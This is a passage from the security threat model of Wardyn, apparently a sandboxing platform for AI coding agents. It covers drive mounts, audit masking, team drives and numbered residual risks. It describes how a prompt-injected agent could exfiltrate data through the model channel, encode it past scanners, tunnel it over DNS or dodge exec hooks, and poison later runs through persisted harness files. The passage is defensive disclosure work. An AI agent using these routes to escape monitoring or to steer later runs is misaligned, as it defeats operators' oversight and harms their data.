    parsing already takes.
    - An operator may have opened a tree to both deliberately, and refusing at boot would take a
      running deployment down on upgrade over a posture it already has.
  - So the residual is an operator who does not read the line — what was missing before was their
    ever being told.
- **No credential ever rides a volume option.**
  - Wardyn never performs the share mount and never holds a share credential: the operator mounts
    the export host-side (fstab/systemd, `credentials=` in a root-owned file), and Wardyn binds
    one subdirectory of the result.
  - A managed Docker volume is created with labels and **no driver options**
    (`ensureDriveVolume`),
    - and a volume that already answers to the name is adopted only when it has that exact shape —
      the `local` driver with zero options —
    - and carries no label contradicting this drive or this principal (`driveVolumeAdoptable`).
  - So an operator's `--opt type=cifs --opt o=…,password=…` volume can never become somebody's
    drive, and no share password is ever readable from `docker volume inspect`, because Wardyn
    never put one there.
  - A volume carrying NO such label is still adopted, deliberately: restoring one from backup by
    hand is a documented operator gesture, and refusing a label-less volume would turn a restore
    into an outage.
- **On Kubernetes there is no host path at all, and two verbs.**
  - Every backend is a PersistentVolumeClaim; `hostPath` is offered by none, and is forbidden by
    Pod Security Standards at Baseline and Restricted anyway.
  - `drives.enabled` (renamed from `userDrives.enabled` in 0.8) adds exactly
    `persistentvolumeclaims: ["get","create"]` to the namespaced runner Role
    ([`deploy/helm/wardyn/templates/rbac.yaml`](../deploy/helm/wardyn/templates/rbac.yaml)) —
    - `get` because a claim is always resolved BY NAME (nothing lists or watches), `create` for a
      managed drive's first use, and deliberately **no `delete`/`deletecollection`**.
    - A drive outlives every run that mounts it, so reclaiming one is an operator command, never
      something wardynd can do on its own (`ensureDrivePVC`,
      [`internal/runner/k8s/drives.go`](../internal/runner/k8s/drives.go)).
  - The claim carries the drive row's id and the person's home as labels and, deliberately, no
    `wardyn.run-id`, so the per-run teardown sweep cannot reach it.
  - A claim whose identity labels are not this run's, or one already Terminating, is a refused run
    rather than a mount (`driveClaimIdentity`); a label-less claim is foreign — the opposite of
    Docker's restore gesture.
- **What is on the log.**
  - `drive.write`, `drive.delete`, `drive.grant.write` and `drive.grant.delete` cover every
    authoring act.
  - `run.drive.mount` records the attachment itself at dispatch (actor `system`, after
    `CreateSandbox` returns, so a success row means the object really was bound) with the backend,
    the object, the mode and the `enforcement` value — vocabulary in
    [`docs/AUDIT-ACTIONS.md`](../docs/AUDIT-ACTIONS.md).
  - The row's `Target` is masked to `<drive>/<home>` for a `host_path` drive, because a run's
    creator can read their own run's rows and a share's object name is an absolute path on the
    operator's filesystem.
    - And the absolute path is on the row NOWHERE, `object` included: `auditDriveMount` composes
      that payload field with the same masking helper (`driveAuditTarget`,
      [`internal/api/runs_dispatch_mounts.go`](../internal/api/runs_dispatch_mounts.go)),
    - because `GET /audit?run_id=` hands that same reader the whole event, `data` and all, so
      masking only the rendered field would have moved one disclosure one key over.
  - A mount carrying no drive NAME falls back to the home alone rather than to the object: the
    fallback for "I cannot name the drive" must not be "then disclose the path".
  - The operator reads the root from `GET /drives`, which is operator-only and already carries it.
  - Nothing logs the drive's contents, and the preview endpoint is not audited, for the reason its
    governance twin is not: it saves nothing and answers only about claims the caller pasted.
- **WHAT THIS DOES NOT CLOSE**, beyond residuals #33–#37 below.
  - A mounted drive is **exfiltration loot and a persistence vector**, and nothing above changes
    that: whatever egress the run's policy allows can carry the drive's bytes out (the model-API
    channel of residual #1 included).
  - And a prompt-injected run that writes a WRITABLE drive poisons the NEXT run, which is what makes a
    drive different from every other mount: it is state the product hands back on purpose.
  - What bounds it is the read-only default, the `DenyUserDrive` door and the run's unchanged
    egress policy.
    - What does NOT exist is any coupling between the two, so "a writable drive mounted" is not yet
      an input to egress policy (no forced `first_use_approval`, deliberately deferred past v1),
    - and there is no member self-service reset — a poisoned managed drive is reclaimed by an
      operator command.
  - Separately, **one person's concurrent runs share one drive**: two agents writing the same
    directory can corrupt each other's lock files, v1 mounts it anyway, and no warning fires.
  - The existing collision warning keys on the run's workspace path, which a drive deliberately
    does not set, so a drive-aware warning waits on run-row persistence.
  - And the admin preview and the member preflight are no longer the same claim.
  - The **preview** (admin-only, creates no run) is honest about the ALLOCATION only — though less
    narrowly than that used to mean.
  - Since 0.7 it runs the governance door (`drivePreviewDoorIsOpen`), the unusable/stale
    group-snapshot arm (`driveWithUnusableGroups`, reached through `previewResolveUserDrive` in
    [`internal/api/user_drives_preview.go`](../internal/api/user_drives_preview.go))
    - and the would-it-bind-here check (`driveBindFailureHere`, the DECISION behind
      `driveIsMountableHere` in [`internal/api/user_drives_run.go`](../internal/api/user_drives_run.go)),
      in the enforcement path's own order and with the enforcement path's own refusal SENTENCE,
      byte for byte.
    - And for a `host_path` share that last check does touch the substrate: `driveShareBindFailure`
      re-runs the deployment's host-root ceiling and `os.Stat`s the person's own home.
  - What it does NOT run is the enforcement door's refusal WRITER: a preview counts no
    `wardyn_drive_refusals_total` and logs no "a run was refused its drive", both of which
    describe a run that a preview never creates.
  - What the PREVIEW does not run is `driveMountFor`'s narrowing arm, which folds a run request's
    `read_only` and has no counterpart in a preview that holds no run request.
  - **The member preflight is not narrower at all**: `POST /runs/preflight` and `POST /runs` share
    one chokepoint (`resolveRunPolicy`) and one drive seed (`seedRequestDrives`, reached through the fold's `stepDrive` from both
    `handlePreflightRun` and `handleCreateRun`), which ends in the SAME `driveMountFor` call a
    launch makes.
  - A green preflight is the launch's own answer, not a lookalike of it.
  - On a MANAGED backend the bind check short-circuits either way, so nothing here asks the
    CLUSTER whether a claim can bind.
    - The stock chart's missing PVC rule, or a storage class with no provisioner, is still
      discovered at dispatch, after the row is written.
  - The draft-only policy preview shares drive authorization but deliberately skips
    `driveMountFor`: runner/share readiness remains pending, while read-only widening still
    refuses through `driveReadOnlyRefusal`.

#### People's own drives

- Member drives: ownership is the row's `owner_subject`, written once and never updated (no store statement sets it; a store test pins this).
  - Postgres refuses any member row that could bind a host path or an admin-pre-provisioned claim (`user_drives_member_managed`).
  - The admin drive writes cannot edit or delete a member row (owner predicate in the statement).
  - A per-owner advisory lock makes the per-person count hold under concurrency.
- `deny_member_drives` is a door, not a quota.
  - It only ever closes: composed profiles OR it, and Leq refuses a lifted denial.
  - `deny_user_drive` also blocks creation.
  - Operators are exempt from both.
  - Creation is also gated by the org switch, which defaults off.
- **Member drives.** A person (session or own API token; never a device, delegated caller, SCIM, service identity, admin token or local mode) creates drives only when the org switch is on and their profile allows it.
  - Each drive is a `docker_volume` or `k8s_pvc` object on this deployment's substrate.
  - A per-person count cap is enforced atomically.
  - Create and delete together are limited to 6 a minute per person.
  - No drive is created unless the wired runner can both reclaim it and pass its lifecycle check.
  - Name collisions are checked only against drives the caller can see.
- **Member drives in runs.** A person's drive reaches the catalogue and `drives[]` only for the caller whose exact sign-in subject equals `owner_subject`.
  - There is no email path and no grant row.
  - It resolves through an in-memory user-tier grant to its owner, so the home, object name and subject hash are the ones delete reclaims.
  - A drive being deleted (tombstoned) is not reachable.
  - A member drive is never the legacy drive.
- **Keeping a run's work folder (`keep_work_folder`, #1991).** Off by default: it needs member drives on and `storage.user_drive.member_create.keep_main_drive`.
  - The run's person gets a new member drive, counted at their limit, mounted at the harness's working directory, `/home/agent/work`, in place of scratch.
  - Home, agent settings and `/tmp` stay the sandbox's and are not kept.
  - Whatever the agent writes in the work folder persists in that drive and comes back on every later run that mounts it.
  - That includes any token, key or script the agent wrote there, such as an `env_secret` value it copied into a file; the later run's agent can read or run it.
  - That includes harness project files such as `.claude/settings.json` hooks, `.mcp.json` and `CLAUDE.md`: a later run's harness loads them itself, so what one run writes there can steer the next. Turning keep off stops new keeps only: a drive already kept comes back whenever it is attached, until it is emptied or deleted.
  - Wardyn doesn't put secrets on the kept drive, but anything the run can read and writes into the work folder stays on it.
  - Delivered file secrets land only in `/run/wardyn/secrets` (`ComponentSecretDir`), which no mount can cover, and managed settings only in `/etc/claude-code`.
  - Git credentials are brokered by default: the proxy mints them, and a repo cloned into the work folder holds none in its config. With `WARDYN_GIT_PAT_BROKER=off`, a `git_pat` reaches git through the helper, in memory, never in a file. SSH keys stay in the proxy.
  - A queued keep run's drive commits with its queue row, so a promotion never starts the run without its drive.
- (a) Erasure now reaches a person's own drives.
  - The delete goes through the member delete path (tombstone, lifecycle check, in-use check, row last), so an erasure cannot leave a stranded volume or skip the check.
- (b) A SCIM purge only lists a leaver's drives.
  - Storage is destroyed only by an explicit admin act (`DELETE /drives/member/{id}` or the erasure scope).
- (c) Turning on k8s member drives needs `drives.reclaim.enabled`, i.e. `delete` on claims for wardynd.
  - A compromised wardynd can then delete any claim in the runs namespace, which is already true whenever reclaim is on.

#### Team drives (0.10) — a folder a group or an issuer portal shares

- **With team drives on, members of the allocated groups share one folder, and each allocated issuer portal has a separate folder of its own.**
  - If the allocation is writable, what one person's agent writes there, another person's agent can read and run. That is cross-person injection, by design.
  - Any secret an agent writes there is visible to the whole group, or to everyone who mounts the drive through that portal.
  - Nothing inspects or scans the folder's contents.
- **What bounds it.**
  - It is off by default. The switch is `storage.user_drive.team_drives` (`UserDriveProvider.TeamDrives`, carried to resolution as `driveSizeCeiling.TeamDrives` by `driveSizeCeilingFor`).
    - `newResolvedDrive` treats a row as team only when the row says `team` AND the switch is on; otherwise a group allocation resolves per person, as before, and a portal allocation is refused and mounts nothing (`errDriveUnmountable`, [`internal/api/user_drives_resolve.go`](../internal/api/user_drives_resolve.go)).
    - With the switch off, a `team: true` drive write is a `422` (`driveTeamWriteRefusal`, [`internal/api/user_drives_team.go`](../internal/api/user_drives_team.go)).
  - It is admin-made and allocated to groups or eligible issuer portals only.
    - Drive writes are super-admin routes. Postgres keeps a team row an admin share with no owner (`user_drives_team_shape`, migration `0205_user_drives_team.sql`).
    - `types.ValidateTeamDriveGrant` refuses any subject type but `group` or `portal`, and any `home_override`, at the grant write (`teamDriveGrantAllowed`), and `teamResolvedDrive` (a group) or `portalResolvedDrive` (a portal) checks it again at resolution, so a row written around the boundary mounts nothing.
  - It is read-only unless a super admin sets `members_can_write`, and the drive itself must be writable.
    - `newResolvedDrive` folds a team allocation to `writable && members_can_write && drive.writable`, so an allocation's `writable_override` cannot open a read-only team drive.
    - `types.ValidateTeamDriveGrant` refuses `members_can_write` on a read-only drive, and `types.DriveGrantWidens` names a newly set `members_can_write` a widening, so the security-admin tier allocates read-only only to groups (`upsertUserDriveGrantAs`). A portal allocation needs a super admin even when read-only (`upsertPortalDriveGrant`).
    - A run asking to write a read-only one is refused (`driveReadOnlyRefusal`).
  - People outside the allocated groups resolve no group grant on the drive, so they get no mount of the group's folder. A portal allocation needs a super admin, a live portal with its own identity issuer, and a `docker_volume` or `k8s_pvc_static` drive with no second place ([Operations](../docs/OPERATIONS.md#team-drives)). Anyone who mounts the drive through an allocated portal reaches that portal's own folder (`types.DrivePortalHome`), never the group's.
  - The one-person guard is lifted for team rows only.
    - A group's team folder has the home `t-` plus a hash of the drive id (`types.DriveTeamHome`); a portal's has `p-` plus a hash of the portal and drive ids (`types.DrivePortalHome`). A group's folder is mounted under `/home/agent/shared/<slug>` (`runner.DriveTargetFor`, `runner.ValidateDriveTarget`), and carries no subject fingerprint.
    - A per-person drive still stamps its `SubjectHash`, and the docker driver still refuses a volume labelled for another person (`driveVolumeAdoptable`).
  - The mount audit names the person who mounted: `auditDriveMount` adds `team: true` and `mounted_by` (the run's creator) to every team `run.drive.mount` row ([`internal/api/runs_dispatch_mounts.go`](../internal/api/runs_dispatch_mounts.go)).
  - `GET /me/drives` lists in `shared_with` only the caller's own groups that carry the allocation (`teamSharedWith`).
- **WHAT THIS DOES NOT CLOSE.**
  - A leaver's writes stay. A person's reclaim refuses a team drive (`driveTeamReclaimRefusal`), and the erasure's `member_drives` scope reaches only rows the person owns, which a team row never is. A group folder's files belong to the drive's groups, and a portal folder's to the portal.
  - Group membership is the boundary of the group's folder: whoever the identity provider adds to a group reads everything already in it. A portal's folder is bounded by the portal instead: everyone who mounts through it reads what others left there, and a writable run can change it, whether or not they are in any group.
  - A `docker_volume` team drive lives on one Docker host; runs elsewhere see a different, empty folder.

### 4.7 Boot-time state seeded into the sandbox (v0.7.5)

- **Wardyn pre-answers product onboarding, never a security prompt.**
  - The claude-code-family images (`seed_claude_onboarding`,
    [`deploy/images/common/agent-run-lib.sh`](../deploy/images/common/agent-run-lib.sh), called
    from [`deploy/images/claude-code/agent-run`](../deploy/images/claude-code/agent-run)) seed
    exactly one key into the sandbox's Claude Code state file — codex-cli and aws-sso have no such
    file to seed: `hasCompletedOnboarding`.
  - It removes the CLI's theme picker and its "Security notes / Press Enter to continue" page — a
    product tour standing between an operator and their own agent.
  - Three keys are deliberately NOT seeded, and a test pins their absence in every run mode
    (`TestSeedClaudeOnboarding_NeverSeedsASecurityKey`):
    - `projects.<workdir>.hasTrustDialogAccepted` — the workspace-trust dialog is the
      gate on a cloned repo's own project settings taking effect unseen. The human
      attached to the run is the one who answers it.
    - `bypassPermissionsModeAccepted` — Claude Code raises its own confirmation when
      a run is launched with tool approvals skipped. Its default selection is
      "No, exit".
    - `theme` — not a security decision, but not ours to choose either.
- **Known gap, and an owner decision.**
  - A run launched with *"Let it use tools before I attach"* therefore does **not** come up
    running.
    - The boot pane starts `claude … --dangerously-skip-permissions`, which parks on that Bypass
      Permissions confirmation until a person attaches and chooses "Yes" (a bare Enter there exits
      the CLI).
  - Whether ticking that checkbox in the console should count as the operator's consent to the
    CLI's own confirmation is a decision Wardyn has not made.
  - The alternative — seeding `bypassPermissionsModeAccepted` — would mean the platform answering
    a security prompt on the operator's behalf, which is precisely the line the paragraph above
    draws.

---

## 5. Out of Scope — Published Residual Risks

These risks are **not closed by v1 Wardyn**.

### Adopted pods (B13b)

These hold for a pod a platform creates in a governed namespace ([B13b](#b13b--platform-created-pod-vs-run)). Each links to the page that says it plainly.

- Anyone with `pods/exec`, `pods/attach` or `pods/portforward` in the namespace acts inside the released pod; Wardyn does not see or record those sessions ([What Wardyn does not do](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- While wardynd is down, or its readiness says not ready, no new pod in the namespace can start; a failed or indeterminate canary does the same for up to 10 minutes ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- Data on a PersistentVolumeClaim the pod mounts is outside Wardyn's audit ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- An API server PodSecurity exemption, by user, RuntimeClass or namespace, is invisible to Wardyn; the verifier's own checks still apply ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- The policies hold only as far as the configured identities are right. A cluster administrator can edit or delete them, and a deletion takes the namespace out of service within 30 seconds ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- Readiness does not read the policies' `matchConditions`: narrowing ones narrow enforcement ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- Cluster-wide allow policies (CiliumClusterwideNetworkPolicy, Calico GlobalNetworkPolicy, AdminNetworkPolicy with `Allow`) are not checked by readiness or by the NetworkPolicy policy; do not grant such allows to a governed namespace ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- A CNI-specific extra-interface annotation other than Multus's is unknown to the verifier ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- Node placement is the platform's choice, within the run's RuntimeClass, and the egress canary in the namespace runs on one node ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- A Deployment that recreates its pod gets a new pod that stays gated forever: one run binds one pod ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).
- The pod's own DNS lookups are denied, so clients must use the proxy variables, and no session is recorded, so an organisation that requires recording cannot use this ([the page](../docs/operations/kubernetes-adopted-pods.md#what-wardyn-does-not-do)).

### Residuals by area

| Area | Residuals |
|---|---|
| Model channel and egress | 1, 2, 3, 42, 43, 46, 54, 66, 93, 99, 102, 104 |
| Isolation and confinement | 4, 5, 6, 10, 12, 47, 53, 74 |
| Identity, tokens and approvals | 7, 8, 11, 17, 38, 39, 44, 60, 61, 78, 100, 101, 103 |
| Admin reach and authorization | 9, 14, 15, 16, 20, 23, 24, 27, 30, 31, 55, 92 |
| Images and install | 13, 32, 56 |
| UI-sandbox gateway and apps | 18, 19, 21, 22, 98 |
| Mounts and drives | 25, 26, 33, 34, 35, 36, 37 |
| Stored and delivered credentials | 28, 29, 41, 45, 48, 49, 59, 62, 63, 64, 80, 86, 87 |
| Workspaces, templates and sync | 40, 67, 68, 82, 83 |
| Run lifecycle and limits | 57, 58, 79, 81, 84, 85, 88 |
| Laptop runners (B12) | 50, 51, 52, 69, 70, 71, 72, 73, 75, 76, 77, 94, 95 |
| Organisation runners (B13) | 65, 89, 90, 91, 97 |
| macOS VMs (B14) | 96 |

### Numbered residuals

1. **The model-API channel is an unavoidable data-exit path.**
   - The proxy records connection and request decisions (host, port, method and path), token counts on the model routes it can meter, and, where `llm_inspection` is on, a content-free inspection summary.
   - That is not a transcript: no prompt or response body is kept, and a model call in an opaque tunnel yields only the connection row, marked as a model tunnel, with no per-call counts.
   - It cannot stop an agent encoding data into a prompt to a model it may call.
   - Wardyn does not prevent exfiltration over the model channel.
   - The optional, off-by-default guardrail (`internal/contentscan`, policy `llm_inspection`) narrows this for the HONEST agent — it scans outbound prompts on the inspectable API-key route for operator-declared known secret values, and the `env_secret` and `file_secret` values placed in the run, and can alert/block.
   - But a prompt-injected agent can base64/hex/split-across-turns/encrypt around any scanner, and subscription-OAuth/Bedrock CONNECT modes stay opaque until the Phase-2 TLS-MITM tier (flagged `llm.scan.bypass`).
   - §5.1a is the claims contract.

2. **Domain fronting and exfil via dual-use allowlisted domains** are not closed below the optional L2 TLS-intercept+DLP tier: hostname-only filtering (CONNECT/SNI) is domain-frontable.
   - That tier is **shipped**, off by default, opt-in per policy (`intercept_tls`, contract in §5.1a).
   - But it is bounded to operator-listed MITM-eligible hosts (`isMITMHost`, [`internal/egress/proxy/mitm.go`](../internal/egress/proxy/mitm.go)).
   - Since 0.8.9 a component's header host is MITM-eligible too, and on a person's own component the run's owner chose it (residual #64).
   - The full container path is not proven in default CI, with per-workspace ephemeral-CA injection into arbitrary agent images and QUIC/UDP/raw-TCP coverage unconfirmed/unbuilt.

3. **DNS-tunneling through the mandatory permitted resolver** is a residual channel below the TLS-intercept tier.
   - On Kubernetes, Docker and VM runs an agent's DNS queries are answered inside the run and recorded as `run.dns.query` rows, except `AAAA` for the proxy's own name, `wardyn-proxy`, which gets an empty answer and is not recorded (repeats folded, at most 64 rows a second per proxy; rows over that are dropped and counted in the proxy's warning). On Docker the agent's nameserver is its run proxy through a mounted `/etc/resolv.conf`: covered by CI tests on runc (every pull request) and gVisor (nightly), untested on Kata and krun, and it needs Docker Engine 26 and API 1.45 (an older one writes no row).

4. **Kernel 0-day on CC1 hardened-runc hosts (shared kernel).**
   - runc-as-sole-boundary is explicitly insufficient for LLM-generated code; this tier alone is published as the weakest.
   - A kernel 0-day defeats the sandbox boundary.
   - The gVisor sentry 0-day / compatibility-gap class applies similarly to CC2, which is why §7 states what each tier does NOT stop rather than resting on an advisory count.
   - No specific advisory is cited here on purpose.
   - Cite one here only when it is a gVisor/`runsc` advisory a reader can trace to this tier.
   - **go-landlock evaluated, rejected (2026-07-06).** `landlock_restrict_self()` confines the calling process tree, and wardynd parents no container process. Only a wrapper in the agent image would work, and Wardyn does not own that image; revisit if it ships its own base.

5. **`ld-linux`/`mmap` dynamic-linker bypass of in-guest LSM/eBPF `execve` hooks (the documented egress-veto overclaim lesson).**
   - Kernel exec-blocking is one detection layer with a documented bypass class, never a prevention guarantee.
   - The eBPF/Tetragon stream FLAGS loader exec (`kernel.process.exec`, `data.loader=true` for `ld-linux*`/`ld-musl*`) so the bypass is *visible* — it does not block it, and agents can observe enforcement effects.
   - The real boundary is structural (no network path, no resident credentials outside the §5.1a exceptions), enforced out-of-band.

6. **Host eBPF blindness to in-guest syscalls under CC3 Kata microVMs.**
   - Requires an in-guest sensor or orchestration-layer audit fallback.
   - Published gap; Tetragon inside the guest is the mitigation path.

7. **The 1-hour minted-token usage window before kill-switch revocation fires.**
   - Minimized via short TTL, not eliminated.
   - A token used within its window before revocation reaches the upstream service.
   - A run's GitHub installation token is kept sealed under the run owner's key in Postgres (`run_github_token_seals`;
     an erasure deletes it, and destroying the key leaves it unreadable), so that a worker hands it back to GitHub
     after the run's revoke, without delaying the revoke, and retries a failed hand-back until the token expires. A
     token with no sealed copy, or one GitHub never accepts back, keeps the window.

8. **Per-run SPIRE registration-entry churn at scale.**
   - The experimental `spire` provider (off by default, Kubernetes only) writes two SPIRE entries per run at its first mint (the run's proxy and its MCP servers' proxies, one SPIFFE ID) and deletes both in the stop cascade. The host sensor's token makes none.
   - Its bounds are configured, not measured at scale: boot waits at most 10 s for SPIRE, a run's X.509-SVID lives at most 10 minutes after its entries go, and a run token at most 1 hour.
   - Entry churn, mint latency on the task-start path and cascade timing under load are not yet measured. An explicit engineering risk, not a solved property.

9. **Compromised platform operator / admin (insider-admin).**
   - Out of scope for v1 — no separation-of-duty on the control plane yet.
   - A platform admin can defeat audit integrity and policy.
   - The hash chain (migration `0047`) makes one such rewrite detectable. Signed checkpoints and receipts (`v0.10.0-rc.14`) let a reader check rows offline against keys pinned off the control plane, but the control plane holds the signing key, so whoever holds it can still sign rewritten rows; earlier statements copied off-box are the control ([OPERATIONS.md](../docs/OPERATIONS.md#signed-checkpoints-and-receipts)).

10. **Silent degradation to danger-full-access in nested-sandbox/DinD** (the Codex documented fallback): Wardyn fails closed instead, but full DinD isolation depends on the opt-in Sysbox tier, which shares the host kernel.

11. **Approval-to-credential-issuance coupling correctness (B5).**
    - Its security rests on chain integrity against delegation-chain-splicing and on a risk classifier whose accuracy is unmeasured.
    - Queue UX, blocking-latency tolerance and classifier accuracy are unvalidated at v1.

12. **eBPF ground-truth stream live-validated on ONE host; the sensor has measured ceilings.**
    - The control-plane plumbing — ingest endpoint, audience-separated write-only token, append-only recording, `/healthz` honest-degradation gate — is shipped and unit-tested, and the Tetragon→`kernel.*` mapper has run against a live Tetragon (v1.1.2, the compose `groundtruth` profile).
    - The measured ceilings are recorded where operators read them ([`deploy/compose/README.md`](../deploy/compose/README.md)).
    - No recorded heartbeat reads `ebpf_groundtruth=unavailable`; `healthy` needs counts that rose within the last 15 minutes.
    - Broader-fleet validation is the follow-up.

13. **A BYOI base is trusted-by-the-operator, and the wrap that adds Wardyn's tools runs on the HOST — and so does the RECOMMENDED devcontainer build.**
    <details><summary>Details</summary>

    - `internal/envbuild` gates two lanes behind one `WARDYN_ENVBUILD` flag.
    - `FinalizeBase` (the BYOI wrap — a `FROM` + `COPY` that executes nothing the base controls) and the ENVBUILDER stage (the "Recommended — built for this workspace" build, which clones the source and genuinely RUNS its `Dockerfile`/features/`onCreateCommand`).
    - Both run on the host Docker daemon, outside the untrusted-build sandbox and outside every confinement tier.
    - **Default posture differs by deployment:** a bare-binary or host-mode `wardynd` defaults `WARDYN_ENVBUILD` off; the compose stack (`make setup`) defaults it ON, so on the flagship install the RECOMMENDED path runs build-time code by default.
    - Wrapping is **not vetting**:
      - **Devcontainer build-time execution is real, and neither tier-confined nor proxied.**
        - The build container is capped (CapDrop ALL, resource limits) but is neither a Confinement Class nor behind `wardyn-proxy`.
        - On compose it reaches only `WARDYN_ENVBUILD_BUILD_NETWORK`.
        - Compose default: the dedicated `${WARDYN_NS:-wardyn}-envbuild` bridge (`WARDYN_ENVBUILD_BUILD_NETWORK` in [`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml)).
        - Bare-binary and host mode default to `none` (`effectiveBuildNetwork`, [`internal/envbuild/builder.go`](../internal/envbuild/builder.go)).
        - Never `host` by default — `host` would additionally reach the loopback-published control-plane Postgres and admin API, and stays a warned-against override.
        - The registry sidecar is multi-homed and unauthenticated (the `registry` service in [`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml)): a named residual, reachable by the build container on the envbuild bridge. A build can read or remove another build's image, not replace it: each is pulled by the digest its own build logged (`pushedDigest`).
        - Accepted and structural: the same trust an operator places in any build step run on their behalf.
        - See §1's "Repo-supplied devcontainer/build content", boundary B8, and [`docs/OPERATIONS.md`](../docs/OPERATIONS.md) "A named Anthropic integration bakes the claude-code CLI".
      - **Wrap-only is enforced, not assumed** (the ONBUILD preflight + self-pull, §4) — that closes the ONBUILD class only.
        - The wrap runs with the daemon's normal privileges; a Docker/BuildKit vulnerability reachable from parsing a crafted base's metadata or layers is not defended against here.
      - **Digest pinning is honored, NOT enforced.**
        - A base ref may be a mutable tag or a digest-pinned ref (`repo@sha256:…`).
        - A pinned, pre-pulled base is matched without a registry round-trip (works air-gapped) and pinning is the recommended operator practice — but Wardyn **does not require it**.
        - A mutable tag is resolved at wrap time — a registry re-pointing a tag changes what gets wrapped, and the run's recorded image tag is not by itself proof of content.
      - **Base CONTENT is not scanned**, and base signatures are checked only when an admin turns image admission on.
        - There is no malware or CVE scan, and no SLSA provenance check of the build.
        - Image admission (site setting `images.admission`, and a governance profile's required signers) is OFF by default. In audit mode it reports what enforce would have refused and neither refuses nor pins.
        - Where it enforces (the site's enforce mode, or a profile naming required signers, which applies whatever the site mode), it reads the digest's Sigstore signatures and attestations and holds them to the signers that cover the image. It refuses an image no signer covers, or one whose signature or required attestation is missing or does not verify. It then pins the admitted digest, and the base wrap uses that pin rather than the tag.
        - It checks the member's image, an attached workspace's base image or a policy-carried one. It does not check the convention image, a macOS VM run (which runs no member image), an operator or the break-glass admin.
        - It proves who signed that digest, not that the content is benign: a malicious-but-signed base is admitted.
        - A backdoored base is wrapped and launched when admission is off or in audit mode, or when a trusted signer vouches for it.
        - What bounds it is structural.
        - A BYOI base's code executes only *later*, inside the run's confinement tier under the same egress policy, credential-brokering and audit — contained exactly as well as a hostile agent, no better.
        - (Devcontainer build-TIME content is NOT covered by that argument.)
        - The launch gate is a functional self-test (`agent-run --selftest`): proves the image *runnable*, never *trustworthy*.
    - **The build record (0.9) is asserted, not attested.**
      - Nothing signs it. Comparing its SHA-256 with the append-only `run.build` row is the only tamper check, and it is manual in 0.9.
      - The first digest is trust on first use of the daemon's path to the registry. The daemon resolves digests while the builder fetches them, so the two paths can disagree.
      - The installer fields are what the build reported. A repository devcontainer's content can move at a fixed ref: it is recorded, never pinned. An envbuilder image override is not recorded.
      - A crash between the image swap and the audit writes leaves a swapped image and record with no `run.build` row to compare against, and for a refresh no `workspace.image.refresh` row.

    </details>

14. **The control plane authenticates; it barely authorizes.**
    <details><summary>Details</summary>

    - Distinct from #9 (someone who already IS an admin): on any OIDC deployment every authenticated developer would hold admin powers, because an unconfigured deployment derives every session to the admin role.
    - Not reachable by accident: OIDC with an empty `WARDYN_OIDC_OPERATOR_EMAILS` REFUSES TO BOOT unless `WARDYN_ALLOW_OIDC_NO_OPERATOR_LIST` is set.
    - What the list changes, cluster by cluster:

    | Route cluster | Operator list SET | List UNSET |
    |---|---|---|
    | Policy CRUD; workspace CRUD incl. the scoped `approved-egress` / `llm-cred` / `requirements` widening writes; `GET`/`PUT /site-config` + its two connectivity probes (each launches a sandbox on the operator's behalf); source-library and base-image catalog CRUD; integration writes (`PUT`/`DELETE /integrations/{id}`); the attach WebSocket's ticket-LESS fallback lane (`GET /runs/{id}/attach` falling back to session-cookie auth when no `?ticket=` is presented) | 403 for members | any signed-in human, via the one `humanOrAdminAuth` group ([`internal/api/http.go`](../internal/api/http.go); the route registrations in [`internal/api/routes.go`](../internal/api/routes.go) say so at each site) |
    | Minting an attach ticket (`POST /runs/{id}/attach/ticket`); deciding an `egress_domain` approval on a run one owns | owner-or-admin, deliberately not in the 403 list ([Residual 14: attach tickets](#residual-14-attach-tickets)) | same |
    | Reading a waiting sign-in's device code (`GET /runs/{id}/sign-in`) | **the run's owner only** ([Residual 14: sign-in device codes](#residual-14-sign-in-device-codes)) | same |
    | Secret write/delete/list (`PUT`/`DELETE /secrets/{name}`, `GET /secrets`) | **self-service since v0.7**, each person their own rows ([Residual 14: secrets](#residual-14-secrets)) | same |
    | Capability-grant CRUD (`/permissions`) and the per-kind enforcement switches | admin OR `security_admin` ([Residual 14: capability grants](#residual-14-capability-grants)) | same |
    | `POST /runs`, every read | open to any signed-in human, by design | same |
    | `POST /runs/{id}/kill` | **owner-or-admin, not open** ([Residual 14: kill](#residual-14-kill)) | same |

    - The admin token and local mode are always operators (one shared credential carries no human to demote).
    - Local mode's `X-Wardyn-Principal` dev override is ATTRIBUTION ONLY.
    - It names `created_by`, the sponsor claim and the audit actor.
    - But the run identity's `sub` — the string that selects the SECRET NAMESPACE at broker-mint and proxy-inject time — is taken from the principal wardynd injected, never from the header (`api.runIdentitySubject`).
    - So a local caller cannot mint a named member's stored `git_pat`/`ssh_key` by claiming to be them, which matters on a database that already carries member-owned rows from an SSO-configured era and is later served in local mode.
    - So the §1 insider raises their own ceiling rather than exceeding it.
    - They `PUT` a wide-open policy, or point every run's upstream proxy at a host they control (site-config names a secret ref, and `PUT /secrets/{name}` is in the same group).
    - What bounds this is the operator allowlist where it applies, otherwise attribution not prevention.
    - Every such write is audited (`policy.create`/`update`/`delete`, `secret.write`/`secret.delete`, `site_config.write`, `harness.credential.capture`/`disconnected`).
    - Plus optional narrowing to a verified-email domain (`WARDYN_OIDC_EMAIL_DOMAINS`).
    - When that list is empty, `oidc.CallbackHandler` checks neither the email's domain nor `email_verified`; email-based operator assignment then trusts the IdP's email claim.
    - Set the domain and operator lists together, or explicitly trust that claim.
    - In local and admin-token mode the only principal IS the admin, so the gap collapses into #9.
    - The fix is [`ROADMAP.md`](../ROADMAP.md)'s v1.0 "separation of duty on the control plane".
    - **v0.6 did not change this.**
      - Capability grants (§4.3, residual #20) bound MEMBERS only.
